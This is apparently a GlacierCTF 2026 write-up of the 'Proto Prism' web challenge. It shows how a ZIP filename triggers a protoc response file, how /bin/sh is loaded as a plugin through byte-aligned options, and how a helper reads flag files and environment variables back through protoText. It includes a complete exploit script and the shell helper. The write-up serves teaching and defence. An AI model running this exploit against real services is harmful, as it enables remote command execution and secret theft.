# Proto Prism

**GlacierCTF 2026**

**Category:** Web  
**Challenge:** Proto Prism

### Overview

Proto Prism accepts a ZIP bundle containing `.proto` files and converts their service definitions into an Insomnia collection. The generated collection includes the original protobuf source in each `protoText` field.

The vulnerability was not in the Insomnia format itself. The backend passed filenames to the Protocol Buffers compiler (`protoc`) in a way that allowed an uploaded filename to become a **response-file argument**. A second file in the archive then supplied arbitrary compiler options, including the path of a custom code-generation plugin. By selecting `/bin/sh` as the plugin and carefully arranging bytes in the plugin request, we obtained shell execution. Finally, the exploit wrote the flag into a `.proto` file, which the application reflected in its JSON response.

The exploit chain is:

```text
ZIP upload
    → protos/@args.proto is interpreted as a protoc response-file argument
    → root-level args.proto supplies attacker-controlled compiler flags
    → --plugin=protoc-gen-f3=/bin/sh and --f3_out=. launch a shell
    → --f3_opt injects shell syntax into the binary CodeGeneratorRequest
    → exec sh h; executes our uploaded helper script
    → helper writes the flag into a .proto source file
    → generated Insomnia collection returns the modified protoText
```

### Finding the argument injection

The application provides an `example.zip` containing `protos/service.proto`. Uploading it produces an Insomnia JSON collection with a workspace, a protobuf file, and the `GetOrder` and `WatchOrder` gRPC requests.

We initially tested filenames with leading dashes and special characters. Most ordinary names were accepted, but `protos/@args.proto` alone failed with HTTP 400. The behavior changed when we added a file named `args.proto` **at the ZIP root**:

| ZIP contents / `args.proto` content | HTTP |
| --- | --- |
| Official `service.proto` only | 200 |
| `service.proto` + `protos/@args.proto` | 400 |
| Above + empty root `args.proto` | 200 |
| Above + root `args.proto` containing `service.proto` | 200 |
| Above + root `args.proto` containing `--error_format=gcc` | 200 |
| Above + root `args.proto` containing `--error_format=fork3_invalid` | 400 |

The contrast between valid and invalid `--error_format` values established that `protoc` was parsing the root-level `args.proto` as a response file, rather than merely treating it as uploaded content.

An important detail was the ZIP metadata. Recreating entries with Python's default `ZipInfo` attributes caused otherwise valid controls to fail. The working archive builder copied the metadata from the official example entry:

```python
import copy
import zipfile

with zipfile.ZipFile('example.zip') as z:
    template = z.infolist()[0]

def add_file(z, filename, content):
    info = copy.copy(template)
    info.filename = filename
    z.writestr(info, content)
```

### Turning compiler arguments into plugin execution

Once we controlled the response file, we registered a custom protobuf plugin:

```text
--plugin=protoc-gen-f3=/bin/true
--f3_out=.
```

`--plugin` specifies the executable and `--f3_out=.` requests the corresponding generator. The critical distinction is that registering a plugin alone does not run it; the output flag is what invokes it.

We checked execution by changing only the executable:

| Plugin executable | HTTP |
| --- | --- |
| `/bin/true` | 200 |
| `/bin/false` | 400 |
| `/nonexistent/f3` | 400 |
| `/bin/true` (repeat) | 200 |

This gave strong evidence that the application was launching an attacker-selected executable. However, passing `/bin/sleep 3` as the plugin path failed: the plugin setting expected a path, not a shell command line.

### Exploiting the binary plugin request

The protobuf compiler sends a serialized `CodeGeneratorRequest` to a plugin's standard input. Setting `/bin/sh` as the plugin makes the shell interpret that **binary protobuf message** as shell input. Most bytes are not valid shell syntax, so simply pointing the plugin at `/bin/sh` returned HTTP 400.

The breakthrough was the plugin parameter. The `--f3_opt` flag populates the request's `parameter` field, and its length is encoded as a protobuf varint. For a **10-byte parameter**, the length byte is `0x0a` — also the newline character for the shell.

We used a single compilable file named `#foo.proto`, also 10 bytes long, to keep the beginning of the request predictable, and supplied:

```text
--plugin=protoc-gen-f3=/bin/sh
--f3_opt=sleep 3;#x
--f3_out=.
```

`sleep 3;#x` is exactly 10 bytes. The newline represented by the serialized length byte positions this text as an executable shell command; `#x` comments out the rest of the shell line.

The timing test confirmed the effect:

| `--f3_opt` value | HTTP | Response times |
| --- | --- | --- |
| `sleep 0;#x` (10 bytes) | 400 | 1.311 s, 1.298 s |
| `sleep 3;#x` (10 bytes) | 400 | 4.339 s, 4.268 s |
| `sleep 3;#xx` (11 bytes) | 400 | 1.295 s |

The median response-time difference between the 10-byte controls was **2.999 seconds**. The 11-byte control lost the delay, supporting the byte-alignment hypothesis. This provided timing-based evidence of shell command execution even though `protoc` still returned an error through the application (HTTP 400).

### Escaping the 10-byte limit

Ten bytes are not enough to hold a useful flag-reading payload. Instead, we used those bytes to invoke a script stored as an ordinary auxiliary file in the same ZIP archive.

The first working parameter was:

```text
sh helper;
```

The root-level `helper` file contained a normal shell script. It did not require executable permissions because the shell interpreted it directly. With `sleep 3` inside `helper`, the request took roughly three seconds longer than with `sleep 0`, confirming execution of the uploaded script.

The remaining issue was that the parent shell resumed parsing binary protobuf bytes after the helper returned, which resulted in HTTP 400. We fixed that with a different, still exactly 10-byte parameter:

```text
exec sh h;
```

Here `exec` replaces the plugin shell process with a new shell interpreting the uploaded root-level file `h`. The replacement process can exit cleanly, without continuing through the protobuf request's trailing binary data.

This change gave HTTP 200 for a helper containing `exit 0` and HTTP 200 with an additional two-second delay when the helper contained `sleep 2`.

### Reading the flag through `protoText`

The application returned the original `.proto` contents as `protoText` in its Insomnia JSON. We tested whether that source was read **after** the plugin finished by appending a unique comment from the helper:

```sh
printf '\n// FORK3_EXEC_RETURN_28\n' >> 'protos/#foo.proto'
exit 0
```

The server returned **HTTP 200**, and `FORK3_EXEC_RETURN_28` appeared both in the raw JSON and in the protobuf resource's `protoText`. This established a reliable, in-band output channel.

The final helper searched common challenge flag locations and selected environment variables. For readable candidate files, it added the contents to the protobuf source as comments, preserving valid `.proto` syntax:

```sh
TARGET='protos/#foo.proto'

record_file() {
    f="$1"
    [ -f "$f" ] && [ -r "$f" ] || return
    value=$(head -c 600 "$f" 2>/dev/null | tr '\r\n' '  ' | tr -cd '[:print:]')
    [ -n "$value" ] || return
    printf '// FLAG_FILE: %s\n' "$f" >> "$TARGET"
    printf '// FLAG_DATA: %s\n' "$value" >> "$TARGET"
}

for f in /flag /flag.txt /app/flag /app/flag.txt \
         /challenge/flag /challenge/flag.txt \
         /root/flag /root/flag.txt ./flag ./flag.txt; do
    record_file "$f"
done
```

The final scan also checked additional standard directories and flag-related environment variables. The flag was recovered through this source-mutation readback. The exact on-server flag location was not established by the shared results, so it is not assumed here.

### Exploit flow

1. Download the official example archive and preserve its ZIP entry metadata.
2. Upload a ZIP with `protos/#foo.proto`, `protos/@args.proto`, root `args.proto`, and root `h`.
3. Make `args.proto` contain the plugin selection, the 10-byte `--f3_opt=exec sh h;`, and `--f3_out=.`.
4. `protoc` expands `@args.proto`, reads the attacker-controlled arguments and invokes `/bin/sh` as its `f3` plugin.
5. The binary `CodeGeneratorRequest` aligns the 10-byte parameter so the shell executes `exec sh h;`.
6. The uploaded helper runs, reads the flag, and appends its value as a comment to `protos/#foo.proto`.
7. The replacement shell exits successfully, allowing the backend to generate its Insomnia collection.
8. Extract the flag from the returned `protoText` field.

### Complete exploit

The following Python script consolidates the attack into a single implementation: it builds the four-file ZIP, launches a temporary challenge instance, submits the archive, and extracts data reflected in `protoText`.

The solver was **reconstructed from the original exploitation workflow**, rather than rerun as one end-to-end script. Its individual primitives and the flag recovery were confirmed during the challenge.

To reproduce it, save the official `example.zip` at `/root/fork3/proto-prism/example.zip` and run the Python code in that environment, with `curl` installed and access to the instance manager at `challs.glacierctf.com:13376`. The service may no longer be available after the competition.

```python
import socket
import subprocess
import zipfile
import copy
import re
import json
import time
from pathlib import Path

ROOT = Path('/root/fork3/proto-prism')
RUN = ROOT / 'phase29'
RUN.mkdir(parents=True, exist_ok=True)

EXAMPLE = ROOT / 'example.zip'
HOST, PORT = 'challs.glacierctf.com', 13376
SPECIAL = '#foo.proto'
PARAMETER = 'exec sh h;'
MARKER = 'FORK3_FLAG_SCAN_29'

assert len(SPECIAL.encode()) == 10
assert len(PARAMETER.encode()) == 10

PROTO = b'''syntax = "proto3";
package fork3.binaryprobe;
message BinaryProbe { string value = 1; }
'''

TRIGGER = b'''syntax = "proto3";
package fork3.trigger;
message Trigger { string value = 1; }
'''

# Maintain the manager TCP connection while the temporary instance runs.
HELPER = r'''#!/bin/sh
TARGET='protos/#foo.proto'
MARK='FORK3_FLAG_SCAN_29'

printf '\n// %s_BEGIN\n' "$MARK" >> "$TARGET"

record_file() {
    f="$1"
    if [ ! -f "$f" ] || [ ! -r "$f" ]; then
        return
    fi
    content=$(head -c 600 "$f" 2>/dev/null | tr '\r\n' '  ' | tr -cd '[:print:]')
    if [ -n "$content" ]; then
        printf '// %s_FILE: %s\n' "$MARK" "$f" >> "$TARGET"
        printf '// %s_DATA: %s\n' "$MARK" "$content" >> "$TARGET"
    fi
}

for f in \
    /flag /flag.txt \
    /app/flag /app/flag.txt \
    /challenge/flag /challenge/flag.txt \
    /home/ctf/flag /home/ctf/flag.txt \
    /home/chall/flag /home/chall/flag.txt \
    /home/user/flag /home/user/flag.txt \
    /root/flag /root/flag.txt \
    /srv/flag /srv/flag.txt \
    /tmp/flag /tmp/flag.txt \
    ./flag ./flag.txt ../flag ../flag.txt
do
    record_file "$f"
done

for dir in /app /challenge /home /srv /opt /workspace /tmp; do
    if [ -d "$dir" ]; then
        find "$dir" -maxdepth 4 -type f \
            \( -iname flag -o -iname flag.txt -o -iname '*flag*.txt' \) \
            2>/dev/null
    fi
done | head -n 30 | while IFS= read -r f; do
    record_file "$f"
done

env | grep -Ei '(^|_)(flag|ctf)(_|=)|glacier' 2>/dev/null | \
    head -n 12 | while IFS= read -r line; do
        safe=$(printf '%s' "$line" | tr '\r\n' '  ' | tr -cd '[:print:]')
        printf '// %s_ENV: %s\n' "$MARK" "$safe" >> "$TARGET"
    done

printf '// %s_END\n' "$MARK" >> "$TARGET"
exit 0
'''

if not EXAMPLE.is_file() or not zipfile.is_zipfile(EXAMPLE):
    raise SystemExit('Missing official example.zip')

with zipfile.ZipFile(EXAMPLE) as archive:
    infos = archive.infolist()
    if len(infos) != 1 or infos[0].filename != 'protos/service.proto':
        raise SystemExit('Unexpected example archive')
    official_entry = infos[0]

def zip_entry(name):
    info = copy.copy(official_entry)
    info.filename = name
    return info

ARGS = (
    '--plugin=protoc-gen-f3=/bin/sh\n'
    '--f3_opt=' + PARAMETER + '\n'
    '--f3_out=.\n'
).encode()

PAYLOAD = RUN / 'payload.zip'
with zipfile.ZipFile(PAYLOAD, 'w') as archive:
    archive.writestr(zip_entry('protos/' + SPECIAL), PROTO)
    archive.writestr(zip_entry('protos/@args.proto'), TRIGGER)
    archive.writestr(zip_entry('args.proto'), ARGS)
    archive.writestr(zip_entry('h'), HELPER.encode())

with zipfile.ZipFile(PAYLOAD) as archive:
    assert archive.testzip() is None
    assert archive.read('args.proto') == ARGS
    assert archive.read('h') == HELPER.encode()

print('PAYLOAD:', PAYLOAD)
print('ARGUMENTS:', ARGS.decode())

# Maintain the manager TCP connection while the temporary instance runs.
manager = None
try:
    manager = socket.create_connection((HOST, PORT), timeout=8)
    manager.settimeout(8)
    banner = manager.recv(4096).decode('utf-8', 'replace')
    if 'Press [ENTER]' not in banner:
        raise RuntimeError('Unexpected instance manager banner')
    manager.sendall(b'\n')

    reply = ''
    base = None
    deadline = time.monotonic() + 20
    while time.monotonic() < deadline:
        try:
            chunk = manager.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        reply += chunk.decode('utf-8', 'replace')
        match = re.search(
            r'https://[A-Za-z0-9.-]+\.proto-prism\.web\.glacierctf\.com',
            reply
        )
        if match:
            base = match.group(0)
            break

    if not base:
        raise RuntimeError('Could not obtain an instance URL')
    print('INSTANCE:', base)

    def request(path, archive_path=None, label='response'):
        outfile = RUN / (label + '.response')
        command = [
            'curl', '-4', '-sS', '--http1.1',
            '--connect-timeout', '5', '--max-time', '25',
            '--retry', '0', '-o', str(outfile), '-w', '%{http_code}'
        ]
        if archive_path is not None:
            command += [
                '-F', 'bundle=@' + str(archive_path) + ';type=application/zip'
            ]
        proc = subprocess.run(
            command + [base + path],
            capture_output=True, text=True, timeout=29
        )
        body = outfile.read_bytes() if outfile.exists() else b''
        return proc.stdout.strip(), body, proc.stderr.strip()

    ready = False
    for attempt in range(5):
        status, _, _ = request('/', label='ready')
        if status == '200':
            ready = True
            break
        if attempt != 4:
            time.sleep(2)
    if not ready:
        raise RuntimeError('Temporary instance not ready')

    status, response, stderr = request(
        '/generate', PAYLOAD, label='flag_scan'
    )
    print('HTTP:', status)
    print('RESPONSE_BYTES:', len(response))
    if stderr:
        print('CURL_ERROR:', stderr[:200])
    if status != '200':
        raise RuntimeError('Bundle processing failed')

    data = json.loads(response)
    resources = data.get('resources', [])
    proto_texts = [
        item.get('protoText', '')
        for item in resources
        if isinstance(item, dict) and item.get('_type') == 'proto_file'
    ]
    output_lines = [
        line for proto_text in proto_texts
        for line in proto_text.splitlines()
        if MARKER in line
    ]
    print('PROTO_FILES:', [
        item.get('name') for item in resources
        if isinstance(item, dict) and item.get('_type') == 'proto_file'
    ])
    print('--- REFLECTED SCRIPT OUTPUT ---')
    print('\n'.join(output_lines) if output_lines else 'NO_MARKER_RETURNED')

    candidates = list(dict.fromkeys(re.findall(
        r'(?i)(?:glacier|gctf|flag|ctf)[a-z0-9_]*\{[^{}\r\n]{3,240}\}',
        '\n'.join(output_lines)
    )))
    for candidate in candidates:
        print('FLAG_CANDIDATE:', candidate)
    if not candidates:
        print('HOLD: No flag candidate found in reflected data')
finally:
    if manager is not None:
        manager.close()
```

The four attacker-controlled ZIP members have distinct roles:

| Archive member | Role |
| --- | --- |
| `protos/#foo.proto` | The sole ordinary protobuf compilation target and the later `protoText` readback surface |
| `protos/@args.proto` | Trigger name that causes `protoc` to expand its response file |
| `args.proto` | Root response file carrying `--plugin`, `--f3_opt` and `--f3_out` |
| `h` | Shell script executed via the 10-byte parameter `exec sh h;` |

### Flag

```text
gctf{resp0nse_files_are_arguments_t00}
```

### Takeaway

The ZIP was presented as a container for protobuf source, but one specially named file crossed the boundary into **compiler command-line arguments**. That unlocked a second boundary: user-controlled plugin configuration became process execution. The final trick was not merely invoking a shell; it was aligning a binary protobuf field so its bytes became shell syntax, then using `exec` to avoid parsing the remaining binary input.

The final readback depended on the application's post-compilation handling of `.proto` source: a helper could append a comment containing the flag, which was then returned in `protoText`. The broader lesson is to keep uploaded filenames and file contents from influencing compiler arguments, executable selection, or later response generation.
